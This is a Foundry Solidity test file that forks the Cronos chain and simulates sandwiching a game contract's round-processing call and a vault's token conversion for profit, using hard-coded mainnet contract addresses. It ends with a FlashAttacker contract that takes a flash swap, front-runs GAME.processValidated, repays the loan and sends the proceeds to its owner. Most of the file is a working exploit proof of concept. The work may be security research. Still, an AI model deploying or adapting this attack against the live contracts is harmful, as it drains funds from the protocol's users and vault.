// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import {Test} from "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); function approve(address,uint256) external returns(bool); }
interface IMarket { struct Route { bytes data; address[] refs; } function route(address,address) external view returns(Route memory); function stockOf(address) external view returns(uint256); function convert(address,address,uint256,address) external returns(uint256); }
interface IAdapter { function swapExactIn(address,address,uint256,uint256,address,uint64,bytes calldata) external returns(uint256); }
interface IGame { function processValidated(uint64,uint64) external; }
interface IEscrow { function rounds(uint64) external view returns(uint64,uint64,uint128,bool); function append(uint64,uint64,address,uint64[] calldata,uint32) external; }
interface IV2Pair { function swap(uint256,uint256,address,bytes calldata) external; }
contract ForkEx97 is Test {
    IERC20 constant USDC = IERC20(0x3D7F2C478aAfdB65542BCB44bCeeC05849999d2D);
    IERC20 constant XTC = IERC20(0xe45Fe733bC8617FA6Dac8437Fc44B5ffFA949991);
    IERC20 constant CANDY = IERC20(0x06C04B0AD236e7Ca3B3189b1d049FE80109C7977);
    IMarket constant MARKET = IMarket(0x681CbdC19d25705A03E71D431CC47693c69f0299);
    IAdapter constant ADAPTER = IAdapter(0x5FE01caeE2389c9D71ee0F7b26a938167cf21bd4);
    IGame constant GAME = IGame(0x750DFB2EE21e9cEb361fdb7bAe2C74AD8D427a51);
    IEscrow constant ESCROW = IEscrow(0x4253fbD3c0DbdaD1919F1aAA8e69F63E8A9DeaFa);
    address constant VAULT = 0x0F7AA5b029d86596f44875F98EfD9713F9C377B4;
    address constant USDC_OLD = 0x3D7F2C478aAfdB65542BCB44bCeeC05849999d2D;
    function setUp() public {
        vm.createSelectFork(vm.envString("CRONOS_ARCHIVE_RPC"), 112984658);
    }
    function _swap(address tin,address tout,uint256 amt,bytes memory route) internal returns(uint256 out){
        IERC20(tin).transfer(address(ADAPTER),amt);
        uint256 b=IERC20(tout).balanceOf(address(this));
        ADAPTER.swapExactIn(tin,tout,amt,1,address(this),uint64(block.timestamp),route);
        out=IERC20(tout).balanceOf(address(this))-b;
    }
    function test_recent_round15_profit() public {
        (uint64 last,uint64 val,uint128 cash,bool closed)=ESCROW.rounds(15);
        emit log_named_uint("last",last); emit log_named_uint("val",val); emit log_named_uint("cash",cash); emit log_named_uint("closed",closed?1:0);
        assertEq(last,24); assertEq(val,19); assertEq(cash,18400000); assertEq(closed,false);
        IMarket.Route memory rU2C=MARKET.route(address(USDC),address(CANDY));
        IMarket.Route memory rC2U=MARKET.route(address(CANDY),address(USDC));
        deal(address(USDC),address(this),20e6);
        uint256 sb=MARKET.stockOf(address(CANDY));
        uint256 c=_swap(address(USDC),address(CANDY),20e6,rU2C.data);
        emit log_named_uint("frontCandy",c);
        GAME.processValidated(15,24);
        uint256 sa=MARKET.stockOf(address(CANDY));
        emit log_named_uint("stockBefore",sb); emit log_named_uint("stockAfter",sa);
        assertEq(sb,sa);
        uint256 cbal=CANDY.balanceOf(address(this));
        uint256 u=_swap(address(CANDY),address(USDC),cbal,rC2U.data);
        uint256 fin=USDC.balanceOf(address(this));
        emit log_named_uint("usdcOut",u); emit log_named_uint("finalUsdc",fin);
        assertGt(fin,20e6);
        emit log_named_uint("profit",fin-20e6);
    }
    function test_recent_control() public {
        IMarket.Route memory rU2C=MARKET.route(address(USDC),address(CANDY));
        IMarket.Route memory rC2U=MARKET.route(address(CANDY),address(USDC));
        deal(address(USDC),address(this),20e6);
        _swap(address(USDC),address(CANDY),20e6,rU2C.data);
        _swap(address(CANDY),address(USDC),CANDY.balanceOf(address(this)),rC2U.data);
        uint256 fin=USDC.balanceOf(address(this));
        emit log_named_uint("controlFinalUsdc",fin);
        assertLt(fin,20e6);
    }
    function test_live_pin_no_pending() public {
        vm.createSelectFork(vm.envString("CRONOS_ARCHIVE_RPC"), 113836948);
        uint256 pending;
        for(uint64 r=1;r<=17;r++){
            (uint64 last,uint64 val,uint128 cash,bool closed)=ESCROW.rounds(r);
            emit log_named_uint("round",r); emit log_named_uint("last",last); emit log_named_uint("val",val); emit log_named_uint("cash",cash); emit log_named_uint("closed",closed?1:0);
            if(!closed && last>val && val>0) pending++;
        }
        emit log_named_uint("pendingCount",pending);
        assertEq(pending,0);
        // direct control roundtrip at live pin
        IMarket.Route memory rU2C=MARKET.route(address(USDC),address(CANDY));
        IMarket.Route memory rC2U=MARKET.route(address(CANDY),address(USDC));
        deal(address(USDC),address(this),20e6);
        _swap(address(USDC),address(CANDY),20e6,rU2C.data);
        _swap(address(CANDY),address(USDC),CANDY.balanceOf(address(this)),rC2U.data);
        uint256 fin=USDC.balanceOf(address(this));
        emit log_named_uint("liveControlFinalUsdc",fin);
        emit log_named_uint("liveControlLoss",20e6-fin);
    }
    function _simVictimCandy(uint256 frontIn,uint256 victimAmt) internal returns(uint256 fin,uint256 sb,uint256 sa){
        IMarket.Route memory rU2C=MARKET.route(address(USDC),address(CANDY));
        IMarket.Route memory rC2U=MARKET.route(address(CANDY),address(USDC));
        deal(address(USDC),address(this),frontIn);
        sb=MARKET.stockOf(address(CANDY));
        _swap(address(USDC),address(CANDY),frontIn,rU2C.data);
        deal(address(USDC),VAULT,victimAmt);
        vm.prank(VAULT);
        USDC.approve(address(MARKET),victimAmt);
        vm.prank(VAULT);
        try MARKET.convert(address(USDC),address(CANDY),victimAmt,VAULT) returns(uint256 outVal){ emit log_named_uint("victimOut",outVal); }
        catch (bytes memory err){ emit log_named_bytes("victimErr",err); }
        sa=MARKET.stockOf(address(CANDY));
        _swap(address(CANDY),address(USDC),CANDY.balanceOf(address(this)),rC2U.data);
        fin=USDC.balanceOf(address(this));
    }
    function test_live_sim_victim_80_280() public {
        vm.createSelectFork(vm.envString("CRONOS_ARCHIVE_RPC"), 113836948);
        uint256[10] memory sizes=[uint256(20e6),40e6,60e6,80e6,100e6,150e6,200e6,300e6,400e6,500e6];
        for(uint i;i<sizes.length;i++){
            uint256 snap=vm.snapshot();
            (uint256 fin,uint256 sb,uint256 sa)=_simVictimCandy(sizes[i],280e6);
            emit log_named_uint("frontIn",sizes[i]);
            emit log_named_uint("final",fin);
            emit log_named_uint("profit",fin>sizes[i]?fin-sizes[i]:0);
            emit log_named_uint("loss",fin<sizes[i]?sizes[i]-fin:0);
            emit log_named_uint("stockDelta",sb-sa);
            vm.revertTo(snap);
        }
    }

    function test_hist_sim_victim_112() public {
        // fork already at 112984658
        uint256[3] memory fronts=[uint256(20e6),40e6,80e6];
        for(uint i;i<fronts.length;i++){
            uint256 snap=vm.snapshot();
            IMarket.Route memory rU2C=MARKET.route(address(USDC),address(CANDY));
            IMarket.Route memory rC2U=MARKET.route(address(CANDY),address(USDC));
            deal(address(USDC),address(this),fronts[i]);
            _swap(address(USDC),address(CANDY),fronts[i],rU2C.data);
            uint256 victimAmt=112e6;
            deal(address(USDC),VAULT,victimAmt);
            vm.prank(VAULT); USDC.approve(address(MARKET),victimAmt);
            vm.prank(VAULT);
            try MARKET.convert(address(USDC),address(CANDY),victimAmt,VAULT) returns(uint256 o){emit log_named_uint("histVictimOut",o);} catch(bytes memory e){emit log_named_bytes("histErr",e);}
            _swap(address(CANDY),address(USDC),CANDY.balanceOf(address(this)),rC2U.data);
            uint256 fin=USDC.balanceOf(address(this));
            emit log_named_uint("front",fronts[i]); emit log_named_uint("simProfit",fin>fronts[i]?fin-fronts[i]:0);
            vm.revertTo(snap);
        }
    }

    function _setupPending(uint64 round,uint64 n,address player,uint64 price,uint32 fee) internal returns(uint64 through, uint64 first){
        (,uint64 funded,,)=ESCROW.rounds(round);
        first=funded+1;
        through=funded+n;
        uint64[] memory prices=new uint64[](n);
        for(uint i;i<n;i++) prices[i]=price;
        uint256 total=uint256(n)*(uint256(price)+uint256(fee));
        deal(address(USDC),address(GAME),total);
        vm.prank(address(GAME)); USDC.approve(address(ESCROW),total);
        vm.prank(address(GAME));
        ESCROW.append(round,first,player,prices,fee);
        // set answeredUpTo in GameLayout vault slot2 bits 64..127
        bytes32 base=0x5b439c9f8ad23a9a9b0182c9596e50b95d20aded03ebc913b585ec6987735f00;
        bytes32 mapSlot=bytes32(uint256(base)+3);
        bytes32 vslot=keccak256(abi.encode(round,mapSlot));
        bytes32 s2=bytes32(uint256(vslot)+2);
        uint256 cur=uint256(vm.load(address(GAME),s2));
        uint256 mask=((uint256(1)<<64)-1)<<64;
        uint256 neu=(cur & ~mask) | (uint256(through)<<64);
        vm.store(address(GAME),s2,bytes32(neu));
        // set backingCapAt[round][through] = 1.2e9 raw USDC (real quote last cap ~1.18e9-1.25e9 > vault marked value)
        bytes32 capMap=bytes32(uint256(12));
        bytes32 inner=keccak256(abi.encode(round,capMap));
        bytes32 capSlot=keccak256(abi.encode(through,inner));
        vm.store(address(GAME),capSlot,bytes32(uint256(3500000)*10*(76-uint256(n))*10000/10500));
    }
    function test_live_actual_process_batch() public {
        vm.createSelectFork(vm.envString("CRONOS_ARCHIVE_RPC"), 113836948);
        uint256[4] memory ns=[uint256(1),5,20,75];
        uint256[7] memory fs=[uint256(20e6),40e6,80e6,150e6,300e6,450e6,480e6];
        for(uint j;j<ns.length;j++){
            for(uint i;i<fs.length;i++){
                uint256 snap=vm.snapshot();
                uint64 through;
                { (uint64 thr,)=_setupPending(15,uint64(ns[j]),address(0xBEEF),3500000,180000); through=thr; }
                emit log_named_uint("N",ns[j]); emit log_named_uint("frontIn",fs[i]);
                IMarket.Route memory rU2C=MARKET.route(address(USDC),address(CANDY));
                IMarket.Route memory rC2U=MARKET.route(address(CANDY),address(USDC));
                deal(address(USDC),address(this),fs[i]);
                uint256 sb=MARKET.stockOf(address(CANDY));
                _swap(address(USDC),address(CANDY),fs[i],rU2C.data);
                try GAME.processValidated(15,through) {} catch(bytes memory err){emit log_named_bytes("procErr",err);}
                uint256 sa=MARKET.stockOf(address(CANDY));
                emit log_named_uint("stockUsed",sb>sa?sb-sa:0);
                _swap(address(CANDY),address(USDC),CANDY.balanceOf(address(this)),rC2U.data);
                uint256 fin=USDC.balanceOf(address(this));
                emit log_named_uint("final",fin);
                emit log_named_uint("profit",fin>fs[i]?fin-fs[i]:0);
                emit log_named_uint("loss",fin<fs[i]?fs[i]-fin:0);
                vm.revertTo(snap);
            }
        }
    }
    function test_debug_live_process() public {
        vm.createSelectFork(vm.envString("CRONOS_ARCHIVE_RPC"), 113836948);
        (uint64 through,)=_setupPending(15,1,address(0xBEEF),3500000,180000);
        IMarket.Route memory rU2C=MARKET.route(address(USDC),address(CANDY));
        deal(address(USDC),address(this),20e6);
        _swap(address(USDC),address(CANDY),20e6,rU2C.data);
        GAME.processValidated(15,through);
    }

    function test_live_large_front() public {
        vm.createSelectFork(vm.envString("CRONOS_ARCHIVE_RPC"), 113836948);
        uint256[5] memory fs=[uint256(480e6),500e6,600e6,800e6,950e6];
        for(uint i;i<fs.length;i++){
            uint256 snap=vm.snapshot();
            uint64 through;
            { (uint64 thr,)=_setupPending(15,75,address(0xBEEF),3500000,180000); through=thr; }
            IMarket.Route memory rU2C=MARKET.route(address(USDC),address(CANDY));
            IMarket.Route memory rC2U=MARKET.route(address(CANDY),address(USDC));
            deal(address(USDC),address(this),fs[i]);
            _swap(address(USDC),address(CANDY),fs[i],rU2C.data);
            try GAME.processValidated(15,through) {} catch(bytes memory err){emit log_named_bytes("procErr",err);}
            _swap(address(CANDY),address(USDC),CANDY.balanceOf(address(this)),rC2U.data);
            uint256 fin=USDC.balanceOf(address(this));
            emit log_named_uint("frontIn",fs[i]);
            emit log_named_uint("profit",fin>fs[i]?fin-fs[i]:0);
            vm.revertTo(snap);
        }
    }
    function test_flash_hist_20() public {
        // fork at 112984658
        FlashAttacker fa=new FlashAttacker();
        fa.attack(0xB2C5CA2ca47cc26575aC89EDc15CA4Af5744cfDB,20e6,15,24);
        emit log_named_uint("flashProfitAfterFee",fa.lastProfit());
        assertGt(fa.lastProfit(),2e6);
    }
    function test_flash_live_synth75_450() public {
        vm.createSelectFork(vm.envString("CRONOS_ARCHIVE_RPC"), 113836948);
        (uint64 through,)=_setupPending(15,75,address(0xBEEF),3500000,180000);
        FlashAttacker fa=new FlashAttacker();
        fa.attack(0xB2C5CA2ca47cc26575aC89EDc15CA4Af5744cfDB,450e6,15,through);
        emit log_named_uint("flashProfitAfterFee",fa.lastProfit());
        assertGt(fa.lastProfit(),100e6);
    }
}

interface IVVSPair { function swap(uint256,uint256,address,bytes calldata) external; }
contract FlashAttacker {
    IERC20 constant USDC = IERC20(0x3D7F2C478aAfdB65542BCB44bCeeC05849999d2D);
    IERC20 constant CANDY = IERC20(0x06C04B0AD236e7Ca3B3189b1d049FE80109C7977);
    IMarket constant MARKET = IMarket(0x681CbdC19d25705A03E71D431CC47693c69f0299);
    IAdapter constant ADAPTER = IAdapter(0x5FE01caeE2389c9D71ee0F7b26a938167cf21bd4);
    IGame constant GAME = IGame(0x750DFB2EE21e9cEb361fdb7bAe2C74AD8D427a51);
    address public owner;
    uint256 public lastProfit;
    constructor() { owner = msg.sender; }
    function attack(address pair, uint256 amount, uint64 round, uint64 through) external {
        lastProfit=0;
        IVVSPair(pair).swap(amount,0,address(this),abi.encode(round,through));
        uint256 p=USDC.balanceOf(address(this));
        lastProfit=p;
        USDC.transfer(owner,p);
    }
    function vvsCall(address sender, uint256 amount0, uint256 amount1, bytes calldata data) external {
        require(msg.sender==address(0xB2C5CA2ca47cc26575aC89EDc15CA4Af5744cfDB), "pair");
        require(sender==address(this), "sender");
        (uint64 round,uint64 through)=abi.decode(data,(uint64,uint64));
        IMarket.Route memory rU2C=MARKET.route(address(USDC),address(CANDY));
        IMarket.Route memory rC2U=MARKET.route(address(CANDY),address(USDC));
        USDC.transfer(address(ADAPTER),amount0);
        ADAPTER.swapExactIn(address(USDC),address(CANDY),amount0,1,address(this),uint64(block.timestamp),rU2C.data);
        GAME.processValidated(round,through);
        uint256 cbal=CANDY.balanceOf(address(this));
        CANDY.transfer(address(ADAPTER),cbal);
        ADAPTER.swapExactIn(address(CANDY),address(USDC),cbal,1,address(this),uint64(block.timestamp),rC2U.data);
        uint256 repay=amount0*1000/997+1;
        USDC.transfer(msg.sender,repay);
    }
}
